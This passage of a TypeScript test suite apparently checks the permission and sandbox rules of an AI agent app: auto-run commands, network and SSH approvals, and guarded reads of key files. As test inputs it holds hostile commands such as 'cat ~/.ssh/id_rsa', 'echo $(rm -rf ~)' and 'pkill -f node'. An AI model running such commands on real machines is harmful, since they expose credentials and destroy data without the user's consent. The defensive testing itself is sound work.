    expect(t.calls[0]?.options.instructions).not.toContain(WRITE_RULES)
    expect(resolved(t)).toEqual([])
    t.handle({ type: 'chat.interrupt', chatId: 'main', force: true })

    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere' })
    expect(chatOf(t.core, 'main')).not.toHaveProperty('editAnywhere')
    expect(JSON.parse(readFileSync(chatFile(t, 'main'), 'utf8'))).not.toHaveProperty('editAnywhere')
    t.handle({ type: 'chat.send', chatId: 'main', text: 'edit' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[1]?.options.sandbox).toBeDefined()
  })

  it('with Allow all on, runs a chat unsandboxed and approves edits anywhere, a key file too, without asking', async () => {
    const garage = tempDir()
    const outside = tempDir()
    const t = setup(editScript(join(outside, 'a.ts'), join(outside, '.ssh', 'id_rsa')), garage)
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'allowAll', enabled: true })
    expect(t.messages.at(-1)).toEqual({ type: 'chat.updated', chat: expect.objectContaining({ allowAll: true }) })
    t.handle({ type: 'chat.send', chatId: 'main', text: 'edit' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls[0]?.options).not.toHaveProperty('sandbox')
    expect(resolved(t).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true]])
    expect(t.messages.some((m) => m.type === 'chat.status' && m.status === 'waiting')).toBe(false)
  })

  it('refuses stopping processes by name even with Allow all on, telling the agent to stop them by PID', async () => {
    const command = (toolId: string, cmd: string): FakeStep[] => [
      { type: 'tool.started', toolId, name: 'Bash', kind: 'shell', summary: cmd, input: { command: cmd } },
      { type: 'permission', toolId, name: 'Bash', kind: 'shell', summary: cmd, command: cmd, input: { command: cmd }, output: 'ran' },
    ]
    const script: FakeStep[] = [
      ...command('kill', 'npm run dev & sleep 1; pkill -f node'),
      ...command('grep', 'grep -rn pkill docs'),
      { type: 'turn.completed' },
    ]
    const t = setup(script)
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'allowAll', enabled: true })
    t.handle({ type: 'chat.send', chatId: 'main', text: 'stop the server' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(resolved(t).map((e) => [e.allow, e.auto])).toEqual([[false, true], [true, true]])
    const outputs = entriesOf(t.core, 'main').flatMap((e) => (e.type === 'tool.completed' ? [[e.output, e.isError]] : []))
    expect(outputs).toEqual([[KILL_BY_NAME_MESSAGE, true], ['ran', false]])
    expect(t.messages.some((m) => m.type === 'chat.status' && m.status === 'waiting')).toBe(false)
  })

  it("runs a subagent on its space's permission switches, live, unless it has its own; new spaces start without", async () => {
    const first = setup(textScript)
    const space = createChat(first, { name: 'Space' })
    const file = join(tempDir(), 'a.ts')
    let t = first
    // A worker is removed once its turn ends, so each run starts one afresh from what's saved.
    const freshSub = () => {
      t.core.close()
      mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
      const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: at }
      writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
      t = setup(editScript(file), first.garage)
    }
    // The worker's session, not the space's that its report wakes.
    const edit = async (until_: 'idle' | 'waiting') => {
      const before = t.calls.length
      t.handle({ type: 'chat.send', chatId: 'sub', text: 'edit' })
      await until(() => (until_ === 'idle' ? settled(t.core, 'sub') : statusOf(t.core, 'sub') === until_))
      return t.calls[before]!.options
    }
    freshSub()
    expect((await edit('idle')).sandbox?.writable).toEqual([join(first.garage, 'work', space.id)])

    // Switching edits anywhere on in the space applies to its worker at once, which then asks the user.
    freshSub()
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'editAnywhere', enabled: true })
    expect(chatOf(t.core, 'sub')).not.toHaveProperty('editAnywhere')
    expect(await edit('waiting')).not.toHaveProperty('sandbox')
    const request = entriesOf(t.core, 'sub').findLast((e) => e.type === 'permission.requested')
    if (request?.type !== 'permission.requested') throw new Error('no request')
    t.handle({ type: 'permission.respond', chatId: 'sub', requestId: request.requestId, allow: true })
    await until(() => settled(t.core, 'sub'))
    const sent = t.messages.flatMap((m) => (m.type === 'chat.entry' && m.chatId === 'sub' ? [m.entry] : []))
    expect(sent.findLast((e) => e.type === 'permission.resolved')).toMatchObject({ requestId: request.requestId, allow: true })
    expect(sent.findLast((e) => e.type === 'tool.completed')).toMatchObject({ output: 'written' })

    // Its own switch wins over the space's.
    freshSub()
    t.handle({ type: 'chat.setPermission', chatId: 'sub', name: 'editAnywhere', enabled: false })
    expect((await edit('idle')).sandbox).toBeDefined()

    expect(createChat(t, { name: 'Next' })).not.toHaveProperty('editAnywhere')
    const nope = { type: 'chat.setPermission' as const, chatId: 'nope', name: 'editAnywhere' as const, enabled: true }
    expect(() => t.handle(nope)).toThrow('Unknown chat')
  })

  it('with edits anywhere on by default, runs Home, spaces and subagents that follow it unsandboxed', async () => {
    const first = setup(textScript)
    const space = createChat(first, { name: 'Space' })
    first.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: true })
    expect(first.core.workFolder()).toMatchObject({ editAnywhere: true })
    expect(first.messages.at(-1)).toEqual({ type: 'workFolder.updated', workFolder: first.core.workFolder() })
    expect(JSON.parse(readFileSync(join(first.garage, 'settings.json'), 'utf8')).editAnywhere).toBe(true)
    first.core.close()
    mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
    const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: at }
    writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))

    const t = setup(editScript(join(tempDir(), 'a.ts')), first.garage)
    expect(t.core.workFolder().editAnywhere).toBe(true)
    for (const chatId of ['main', space.id, 'sub']) {
      expect(chatOf(t.core, chatId)).not.toHaveProperty('editAnywhere')
      t.handle({ type: 'chat.send', chatId, text: 'edit' })
      await until(() => statusOf(t.core, chatId) === 'waiting')
      expect(t.calls.at(-1)?.options).not.toHaveProperty('sandbox')
      expect(t.calls.at(-1)?.options.instructions).not.toContain(WRITE_RULES)
      t.handle({ type: 'chat.interrupt', chatId, force: true })
      await until(() => settled(t.core, chatId))
    }

    t.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: false })
    expect(t.core.workFolder()).toMatchObject({ editAnywhere: false })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).editAnywhere).toBe(false)
    t.handle({ type: 'chat.send', chatId: 'main', text: 'edit' })
    await until(() => statusOf(t.core, 'main') === 'idle')
    expect(t.calls.at(-1)?.options.sandbox).toBeDefined()
  })

  it('lets a space turn edits anywhere off while the default is on, and on while it is off', async () => {
    const t = setup(editScript(join(tempDir(), 'a.ts')))
    const space = createChat(t, { name: 'Space' })
    t.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: true })
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'editAnywhere', enabled: false })
    expect(JSON.parse(readFileSync(chatFile(t, space.id), 'utf8')).editAnywhere).toBe(false)
    t.handle({ type: 'chat.send', chatId: space.id, text: 'edit' })
    await until(() => statusOf(t.core, space.id) === 'idle')
    expect(t.calls.at(-1)?.options.sandbox).toBeDefined()
    expect(resolved(t, space.id).map((e) => [e.allow, e.auto])).toEqual([[false, true]])

    t.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: false })
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'editAnywhere', enabled: true })
    t.handle({ type: 'chat.send', chatId: space.id, text: 'edit' })
    await until(() => statusOf(t.core, space.id) === 'waiting')
    expect(t.calls.at(-1)?.options).not.toHaveProperty('sandbox')
  })

  it('reads edits anywhere saved on before the defaults as On', async () => {
    const garage = tempDir()
    writeFileSync(join(garage, 'settings.json'), JSON.stringify({ engines: {}, editAnywhere: true }))
    mkdirSync(join(garage, 'chats', 'old'), { recursive: true })
    const saved = { id: 'old', name: 'Old', engine: 'fake', archived: false, createdAt: at, editAnywhere: true }
    writeFileSync(join(garage, 'chats', 'old', 'chat.json'), JSON.stringify(saved))
    const t = setup(textScript, garage)
    expect(t.core.workFolder().editAnywhere).toBe(true)
    expect(chatOf(t.core, 'old')?.editAnywhere).toBe(true)
    t.handle({ type: 'chat.send', chatId: 'old', text: 'hi' })
    await until(() => statusOf(t.core, 'old') === 'idle')
    expect(t.calls.at(-1)?.options).not.toHaveProperty('sandbox')
  })

  it('with edits anywhere on by default, runs a chat where the machine cannot sandbox', async () => {
    const t = setup(textScript)
    t.handle({ type: 'permission.setDefault', name: 'editAnywhere', enabled: true })
    t.core.close()
    const { adapter, calls } = recording(createFakeAdapter(textScript, 0))
    const machine = { ...localMachine, canSandbox: false }
    const core = openCore({ garage: t.garage, adapters: [adapter], defaultEngine: 'fake', machine, extensions: [mainExtension] })
    cores.push(core)
    core.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true }, () => {})
    core.handle({ type: 'chat.send', chatId: 'main', text: 'hi' }, () => {})
    await until(() => statusOf(core, 'main') === 'idle')
    expect(calls[0]?.options).not.toHaveProperty('sandbox')
  })
})

describe('commands', () => {
  const commandScript = (...commands: string[]): FakeStep[] => [
    ...commands.flatMap((command, i): FakeStep[] => {
      const call = { toolId: `c${i}`, name: 'Bash', kind: 'shell' as const, summary: command, input: { command } }
      return [{ type: 'tool.started', ...call }, { type: 'permission', ...call, command, output: 'ran' }]
    }),
    { type: 'text.completed', text: 'Done' },
  ]
  const resolved = (t: { core: Core }, chatId = 'main') =>
    entriesOf(t.core, chatId).flatMap((e) => (e.type === 'permission.resolved' ? [e] : []))
  const turn = async (t: ReturnType<typeof setup>, chatId = 'main') => {
    t.handle({ type: 'chat.send', chatId, text: 'run' })
    await until(() => statusOf(t.core, chatId) !== 'running')
    const status = statusOf(t.core, chatId)
    if (status === 'waiting') {
      t.handle({ type: 'chat.interrupt', chatId, force: true })
      await until(() => settled(t.core, chatId))
    }
    return status
  }

  it('by default runs a command in a sandboxed chat without asking, logged as automatic', async () => {
    const t = setup(commandScript('npm test', 'ls -la'))
    const space = createChat(t, { name: 'Space' })
    for (const chatId of ['main', space.id]) {
      expect(await turn(t, chatId)).toBe('idle')
      expect(resolved(t, chatId).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true]])
      const outputs = entriesOf(t.core, chatId).flatMap((e) => (e.type === 'tool.completed' ? [e.output] : []))
      expect(outputs).toEqual(['ran', 'ran'])
    }
    expect(t.messages.some((m) => m.type === 'chat.status' && m.status === 'waiting')).toBe(false)
  })

  it('still asks before a command that publishes or reaches the network, anywhere in the command', async () => {
    for (const command of ASK_FIRST_COMMANDS) {
      const t = setup(commandScript(`cd app && ${command} origin`))
      expect(await turn(t), command).toBe('waiting')
      expect(resolved(t)).toEqual([])
    }
    const t = setup(commandScript('git status', 'ghost --help'))
    expect(await turn(t)).toBe('idle')
  })

  it('runs network commands without asking too once that default is on', async () => {
    const t = setup(commandScript(`${ASK_FIRST_COMMANDS[0]} origin`))
    t.handle({ type: 'permission.setDefault', name: 'autoNetworkCommands', enabled: true })
    expect(await turn(t)).toBe('idle')
    expect(resolved(t).map((e) => e.auto)).toEqual([true])
  })

  it('runs ssh to an allowed host without asking, from Settings or the chat, and saves both lists', async () => {
    const t = setup(commandScript('ssh build.example.com make'))
    expect(await turn(t)).toBe('waiting')
    t.handle({ type: 'permission.setSshHosts', hosts: [{ host: ' build.example.com ' }] })
    expect(t.core.workFolder()).toMatchObject({ sshHosts: [{ host: 'build.example.com' }] })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).sshHosts).toEqual([{ host: 'build.example.com' }])
    expect(await turn(t)).toBe('idle')
    expect(resolved(t).map((e) => e.auto)).toEqual([true])
    // A chat's own list adds to Settings', never hides it: with one of its own (even empty), Settings' host still runs.
    t.handle({ type: 'chat.setSshHosts', chatId: 'main', hosts: [{ host: 'other.example.com' }] })
    expect(await turn(t)).toBe('idle')
    t.handle({ type: 'chat.setSshHosts', chatId: 'main', hosts: [] })
    expect(JSON.parse(readFileSync(chatFile(t, 'main'), 'utf8')).sshHosts).toEqual([])
    expect(await turn(t)).toBe('idle')
    t.handle({ type: 'chat.setSshHosts', chatId: 'main' })
    expect(JSON.parse(readFileSync(chatFile(t, 'main'), 'utf8'))).not.toHaveProperty('sshHosts')
    expect(() => t.handle({ type: 'permission.setSshHosts', hosts: [{ host: 'not a host' }] })).toThrow(/isn't a host/)
    t.handle({ type: 'permission.setSshHosts', hosts: [] })
    expect(t.core.workFolder()).not.toHaveProperty('sshHosts')
  })

  describe('Always allow on an SSH card', () => {
    const HOST = 'linux.build.eu.example.org'
    const COPY = `scp -i ~/.ssh/keys/work notes.txt ${HOST}:may/`
    const ENTRY = { host: HOST, key: '~/.ssh/keys/work' }
    // Starts a turn and leaves it waiting on the card: the request as logged.
    const ask = async (t: ReturnType<typeof setup>, chatId: string) => {
      t.handle({ type: 'chat.send', chatId, text: 'run' })
      await until(() => statusOf(t.core, chatId) !== 'running')
      expect(statusOf(t.core, chatId)).toBe('waiting')
      const request = entriesOf(t.core, chatId).findLast((e) => e.type === 'permission.requested')
      if (request?.type !== 'permission.requested') throw new Error('no request')
      return request
    }
    const trust = async (t: ReturnType<typeof setup>, chatId: string, trustHost: 'space' | 'global') => {
      const request = await ask(t, chatId)
      expect(request.sshHost).toEqual(ENTRY)
      t.handle({ type: 'permission.respond', chatId, requestId: request.requestId, allow: true, trustHost })
      await until(() => settled(t.core, chatId))
      expect(resolved(t, chatId).at(-1)).toMatchObject({ allow: true })
      expect(resolved(t, chatId).at(-1)).not.toHaveProperty('auto')
    }
    const settingsHosts = (t: { garage: string }) => JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).sshHosts

    it('offers the one host a copy reaches, and nothing for one it cannot pin down', async () => {
      for (const command of [`scp a.txt one.example.com:x two.example.com:y`, 'ssh $(cat host) ls', `ssh -J jump.example.com ${HOST}`]) {
        const t = setup(commandScript(command))
        const request = await ask(t, 'main')
        expect(request.sshHost, command).toBeUndefined()
        t.handle({ type: 'chat.interrupt', chatId: 'main', force: true })
        await until(() => settled(t.core, 'main'))
      }
      for (const command of [`ssh ${HOST} make`, `rsync -a out/ me@${HOST}:out/`]) {
        const t = setup(commandScript(command))
        expect((await ask(t, 'main')).sshHost, command).toEqual({ host: HOST })
        t.handle({ type: 'chat.interrupt', chatId: 'main', force: true })
        await until(() => settled(t.core, 'main'))
      }
    })

    it("This space adds the host to the space's list only; All spaces to Settings'; removing it asks again", async () => {
      const t = setup(commandScript(COPY))
      const a = createChat(t, { name: 'A' })
      const b = createChat(t, { name: 'B' })
      await trust(t, a.id, 'space')
      expect(JSON.parse(readFileSync(chatFile(t, a.id), 'utf8')).sshHosts).toEqual([ENTRY])
      expect(settingsHosts(t)).toBeUndefined()
      // The next copy in A runs without asking; B still asks.
      expect(await turn(t, a.id)).toBe('idle')
      expect(resolved(t, a.id).at(-1)).toMatchObject({ allow: true, auto: true })
      expect(await turn(t, b.id)).toBe('waiting')
      expect(JSON.parse(readFileSync(chatFile(t, b.id), 'utf8'))).not.toHaveProperty('sshHosts')

      await trust(t, b.id, 'global')
      expect(settingsHosts(t)).toEqual([ENTRY])
      expect(JSON.parse(readFileSync(chatFile(t, b.id), 'utf8'))).not.toHaveProperty('sshHosts')
      expect(await turn(t, b.id)).toBe('idle')
      expect(await turn(t, 'main')).toBe('idle')

      // Removed in Settings and in A's Permissions tab, it asks again.
      t.handle({ type: 'permission.setSshHosts', hosts: [] })
      t.handle({ type: 'chat.setSshHosts', chatId: a.id })
      expect(await turn(t, a.id)).toBe('waiting')
      expect(await turn(t, b.id)).toBe('waiting')
    })

    it("This space adds only the host to the space's list; All spaces reaches a space with a list of its own", async () => {
      const t = setup(commandScript(COPY))
      t.handle({ type: 'permission.setSshHosts', hosts: [{ host: 'build.example.com' }] })
      const a = createChat(t, { name: 'A' })
      await trust(t, a.id, 'space')
      // Settings' host isn't copied in: the lists add up.
      expect(JSON.parse(readFileSync(chatFile(t, a.id), 'utf8')).sshHosts).toEqual([ENTRY])
      expect(settingsHosts(t)).toEqual([{ host: 'build.example.com' }])

      const b = createChat(t, { name: 'B' })
      t.handle({ type: 'chat.setSshHosts', chatId: b.id, hosts: [{ host: 'other.example.com' }] })
      await trust(t, b.id, 'global')
      expect(settingsHosts(t)).toEqual([{ host: 'build.example.com' }, ENTRY])
      // B's own list is left alone, and Settings' host runs there anyway.
      expect(JSON.parse(readFileSync(chatFile(t, b.id), 'utf8')).sshHosts).toEqual([{ host: 'other.example.com' }])
      expect(await turn(t, b.id)).toBe('idle')
      expect(resolved(t, b.id).at(-1)).toMatchObject({ allow: true, auto: true })
    })

    it("a subagent trusts its space's hosts and Settings' together", async () => {
      const first = setup(textScript)
      const space = createChat(first, { name: 'Space' })
      first.core.close()
      mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
      const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: at }
      writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
      // The copy reaches HOST with its key and nothing else: listed in Settings, with the space holding another host.
      const t = setup(commandScript(COPY), first.garage)
      t.handle({ type: 'chat.setSshHosts', chatId: space.id, hosts: [{ host: 'build.example.com' }] })
      t.handle({ type: 'permission.setSshHosts', hosts: [ENTRY] })
      t.handle({ type: 'chat.send', chatId: 'sub', text: 'run' })
      await until(() => settled(t.core, 'sub'))
      const sent = t.messages.flatMap((m) => (m.type === 'chat.entry' && m.chatId === 'sub' ? [m.entry] : []))
      expect(sent.findLast((e) => e.type === 'permission.resolved')).toMatchObject({ allow: true, auto: true })
      expect(sent.findLast((e) => e.type === 'tool.completed')).toMatchObject({ output: 'ran' })
    })

    it("a subagent's This space lands on its space", async () => {
      const first = setup(textScript)
      const space = createChat(first, { name: 'Space' })
      first.core.close()
      mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
      const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: at }
      writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
      const t = setup(commandScript(COPY), first.garage)
      const request = await ask(t, 'sub')
      expect(request.sshHost).toEqual(ENTRY)
      t.handle({ type: 'permission.respond', chatId: 'sub', requestId: request.requestId, allow: true, trustHost: 'space' })
      await until(() => settled(t.core, 'sub'))
      // A worker is removed once its turn ends: its answer as the window got it.
      const sent = t.messages.flatMap((m) => (m.type === 'chat.entry' && m.chatId === 'sub' ? [m.entry] : []))
      expect(sent.findLast((e) => e.type === 'permission.resolved')).toMatchObject({ allow: true })
      expect(sent.findLast((e) => e.type === 'tool.completed')).toMatchObject({ output: 'ran' })
      expect(JSON.parse(readFileSync(chatFile(t, space.id), 'utf8')).sshHosts).toEqual([ENTRY])
      expect(settingsHosts(t)).toBeUndefined()
    })

    it('refuses Always allow with Deny, an unknown scope, or a request with no host', async () => {
      const t = setup(commandScript(COPY))
      const request = await ask(t, 'main')
      const respond = (allow: boolean, trustHost: unknown) => () =>
        t.handle({ type: 'permission.respond', chatId: 'main', requestId: request.requestId, allow, trustHost } as never)
      expect(respond(false, 'space')).toThrow(/approves/)
      expect(respond(true, 'everywhere')).toThrow(/"space" or "global"/)
      expect(statusOf(t.core, 'main')).toBe('waiting')
      const other = setup(commandScript('curl example.com'))
      const plain = await ask(other, 'main')
      expect(plain.sshHost).toBeUndefined()
      expect(() =>
        other.handle({ type: 'permission.respond', chatId: 'main', requestId: plain.requestId, allow: true, trustHost: 'space' }),
      ).toThrow(/no SSH host/)
    })

    it('offers nothing where Allowed SSH hosts would not count: commands asking, or unsandboxed', async () => {
      const t = setup(commandScript(COPY))
      t.handle({ type: 'permission.setDefault', name: 'autoRunCommands', enabled: false })
      expect((await ask(t, 'main')).sshHost).toBeUndefined()
    })
  })

  it('asks before every command once the default is off, and saves the default in settings.json', async () => {
    const t = setup(commandScript('npm test'))
    t.handle({ type: 'permission.setDefault', name: 'autoRunCommands', enabled: false })
    expect(t.core.workFolder()).toMatchObject({ autoRunCommands: false })
    expect(t.messages.at(-1)).toEqual({ type: 'workFolder.updated', workFolder: t.core.workFolder() })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).autoRunCommands).toBe(false)
    expect(await turn(t)).toBe('waiting')
    t.handle({ type: 'permission.setDefault', name: 'autoRunCommands', enabled: true })
    expect(await turn(t)).toBe('idle')
  })

  it("lets a space, Home too, turn a default off or on for itself, saved in its chat.json", async () => {
    const t = setup(commandScript('npm test'))
    const space = createChat(t, { name: 'Space' })
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'autoRunCommands', enabled: false })
    expect(t.messages.at(-1)).toEqual({
      type: 'chat.updated',
      chat: expect.objectContaining({ id: 'main', autoRunCommands: false }),
    })
    expect(JSON.parse(readFileSync(chatFile(t, 'main'), 'utf8')).autoRunCommands).toBe(false)
    expect(await turn(t, 'main')).toBe('waiting')
    expect(await turn(t, space.id)).toBe('idle')

    t.handle({ type: 'permission.setDefault', name: 'autoRunCommands', enabled: false })
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'autoRunCommands', enabled: true })
    expect(await turn(t, space.id)).toBe('idle')

    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'autoRunCommands' })
    expect(chatOf(t.core, space.id)).not.toHaveProperty('autoRunCommands')
    expect(JSON.parse(readFileSync(chatFile(t, space.id), 'utf8'))).not.toHaveProperty('autoRunCommands')
    expect(await turn(t, space.id)).toBe('waiting')
  })

  it('lets a space ask before network commands while the default runs them', async () => {
    const t = setup(commandScript(`${ASK_FIRST_COMMANDS.at(-1)} x`))
    t.handle({ type: 'permission.setDefault', name: 'autoNetworkCommands', enabled: true })
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'autoNetworkCommands', enabled: false })
    expect(await turn(t)).toBe('waiting')
  })

  const fetchScript: FakeStep[] = [
    ...(['WebFetch', 'WebSearch'] as const).flatMap((name, i): FakeStep[] => {
      const call = { toolId: `f${i}`, name, kind: 'fetch' as const, summary: 'example.com', input: { url: 'https://example.com' } }
      return [{ type: 'tool.started', ...call }, { type: 'permission', ...call, output: 'page' }]
    }),
    { type: 'text.completed', text: 'Done' },
  ]

  it('fetches web pages without asking by default, even without the sandbox, and asks once the switch is off', async () => {
    const t = setup(fetchScript)
    const space = createChat(t, { name: 'Space' })
    expect(await turn(t, space.id)).toBe('idle')
    expect(resolved(t, space.id).map((e) => e.auto)).toEqual([true, true])

    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'editAnywhere', enabled: true })
    expect(await turn(t, space.id)).toBe('idle')

    t.handle({ type: 'permission.setDefault', name: 'autoFetch', enabled: false })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).autoFetch).toBe(false)
    expect(await turn(t, space.id)).toBe('waiting')
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'autoFetch', enabled: true })
    expect(await turn(t, space.id)).toBe('idle')
  })

  it("asks before a subagent fetches while its space's fetch switch is off", async () => {
    const first = setup(textScript)
    const space = createChat(first, { name: 'Space' })
    first.handle({ type: 'chat.setPermission', chatId: space.id, name: 'autoFetch', enabled: false })
    first.core.close()
    mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
    const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: new Date().toISOString() }
    writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
    const t = setup(fetchScript, first.garage)
    t.handle({ type: 'chat.send', chatId: 'sub', text: 'fetch' })
    await until(() => statusOf(t.core, 'sub') !== 'running')
    expect(statusOf(t.core, 'sub')).toBe('waiting')
    t.handle({ type: 'chat.interrupt', chatId: 'sub', force: true })
    await until(() => settled(t.core, 'sub'))
  })

  it('asks before every command but plain reads while a chat runs without the sandbox', async () => {
    const t = setup(commandScript('npm test'))
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true })
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'autoRunCommands', enabled: true })
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'autoNetworkCommands', enabled: true })
    expect(await turn(t)).toBe('waiting')
    expect(t.calls.at(-1)?.options).not.toHaveProperty('sandbox')

    t.core.close()
    const { adapter, calls } = recording(createFakeAdapter(commandScript('npm test'), 0))
    const machine = { ...localMachine, canSandbox: false }
    const core = openCore({ garage: t.garage, adapters: [adapter], defaultEngine: 'fake', machine, extensions: [mainExtension] })
    cores.push(core)
    core.handle({ type: 'engine.setEnabled', engine: 'fake', enabled: true }, () => {})
    const unsandboxed = { ...t, core, calls, handle: (m: Parameters<Core['handle']>[0]) => core.handle(m, () => {}) }
    expect(await turn(unsandboxed)).toBe('waiting')
  })

  const readScript = (...steps: { kind: 'read' | 'search'; path?: string }[]): FakeStep[] => [
    ...steps.flatMap(({ kind, path }, i): FakeStep[] => {
      const name = kind === 'read' ? 'Read' : 'Grep'
      const call = { toolId: `r${i}`, name, kind, summary: path ?? '', input: { file_path: path } }
      return [{ type: 'tool.started', ...call }, { type: 'permission', ...call, ...(path && { path }), output: 'read' }]
    }),
    { type: 'text.completed', text: 'Done' },
  ]

  it('reads and searches anywhere without asking by default, sandboxed or not, and asks once the switch is off', async () => {
    const outside = tempDir()
    const t = setup(readScript({ kind: 'read', path: join(outside, 'a.ts') }, { kind: 'search', path: outside }, { kind: 'search' }))
    const space = createChat(t, { name: 'Space' })
    expect(await turn(t, space.id)).toBe('idle')
    expect(resolved(t, space.id).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true], [true, true]])

    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'editAnywhere', enabled: true })
    expect(await turn(t, space.id)).toBe('idle')

    t.handle({ type: 'permission.setDefault', name: 'autoRead', enabled: false })
    expect(JSON.parse(readFileSync(join(t.garage, 'settings.json'), 'utf8')).autoRead).toBe(false)
    expect(await turn(t, space.id)).toBe('waiting')
    t.handle({ type: 'chat.setPermission', chatId: space.id, name: 'autoRead', enabled: true })
    expect(await turn(t, space.id)).toBe('idle')
  })

  it("on Allow within space, a subagent reads in its space's work folder and folders without asking, and asks outside", async () => {
    const docs = tempDir()
    const outside = tempDir()
    const first = setup(textScript)
    const space = createChat(first, { name: 'Space', folders: [docs] })
    first.handle({ type: 'chat.setProfile', chatId: space.id, profile: 'allow-within-space' })
    expect(chatOf(first.core, space.id)).toMatchObject({ profile: 'allow-within-space', autoRead: false, autoReadInSpace: true })
    const workDir = join(first.garage, 'work', space.id)
    // A subagent is removed once its turn ends, so each run starts one afresh from what's saved.
    const withSub = (script: FakeStep[]) => {
      mkdirSync(join(first.garage, 'chats', 'sub'), { recursive: true })
      const saved = { id: 'sub', name: 'Sub', parentId: space.id, worker: true, engine: 'fake', createdAt: at }
      writeFileSync(join(first.garage, 'chats', 'sub', 'chat.json'), JSON.stringify(saved))
      return setup(script, first.garage)
    }
    first.core.close()
    const inside = withSub(readScript({ kind: 'read', path: join(workDir, 'a.ts') }, { kind: 'read', path: join(docs, 'b.md') }, { kind: 'search', path: docs }))
    // It has no switches of its own: it follows its space's.
    expect(chatOf(inside.core, 'sub')).toBeDefined()
    expect(chatOf(inside.core, 'sub')).not.toHaveProperty('autoReadInSpace')
    // Its entries go with it when its turn ends, so they're read from what was sent.
    const sentResolved = (t: ReturnType<typeof setup>) =>
      t.messages.flatMap((m) => (m.type === 'chat.entry' && m.chatId === 'sub' && m.entry.type === 'permission.resolved' ? [m.entry] : []))
    inside.handle({ type: 'chat.send', chatId: 'sub', text: 'read' })
    await until(() => settled(inside.core, 'sub'))
    expect(sentResolved(inside).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true], [true, true]])
    inside.core.close()
    const elsewhere = withSub(readScript({ kind: 'read', path: join(outside, 'a.ts') }))
    elsewhere.handle({ type: 'chat.send', chatId: 'sub', text: 'read' })
    await until(() => statusOf(elsewhere.core, 'sub') === 'waiting')
    expect(sentResolved(elsewhere)).toEqual([])
    elsewhere.handle({ type: 'chat.interrupt', chatId: 'sub', force: true })
    await until(() => settled(elsewhere.core, 'sub'))
  })

  it('still asks before reading a login or key, or searching a folder that holds one', async () => {
    for (const step of [
      { kind: 'read' as const, path: join(homedir(), '.ssh', 'id_rsa') },
      { kind: 'read' as const, path: '.env' },
      { kind: 'search' as const, path: homedir() },
      { kind: 'search' as const, path: join(tempDir(), '.env*') },
    ]) {
      const t = setup(readScript(step))
      expect(await turn(t), step.path).toBe('waiting')
      expect(resolved(t)).toEqual([])
    }
    const t = setup(readScript({ kind: 'read', path: 'x' }))
    const accounts = join(t.garage, 'accounts', 'fake.json')
    t.core.close()
    const again = setup(readScript({ kind: 'read', path: accounts }), t.garage)
    expect(await turn(again)).toBe('waiting')
  })

  it('runs plain read commands without asking even without the sandbox, and asks for the rest', async () => {
    const t = setup(commandScript('ls -la', 'git log --oneline | head', 'cat ~/.ssh/id_rsa'))
    t.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true })
    expect(await turn(t)).toBe('waiting')
    expect(t.calls.at(-1)?.options).not.toHaveProperty('sandbox')
    expect(resolved(t).map((e) => [e.allow, e.auto])).toEqual([[true, true], [true, true]])

    for (const command of ['ls > x', 'git branch -D x', 'echo $(rm -rf ~)', 'npm test']) {
      const each = setup(commandScript(command))
      each.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true })
      expect(await turn(each), command).toBe('waiting')
    }

    const off = setup(commandScript('ls'))
    off.handle({ type: 'chat.setPermission', chatId: 'main', name: 'editAnywhere', enabled: true })
    off.handle({ type: 'chat.setPermission', chatId: 'main', name: 'autoRead', enabled: false })
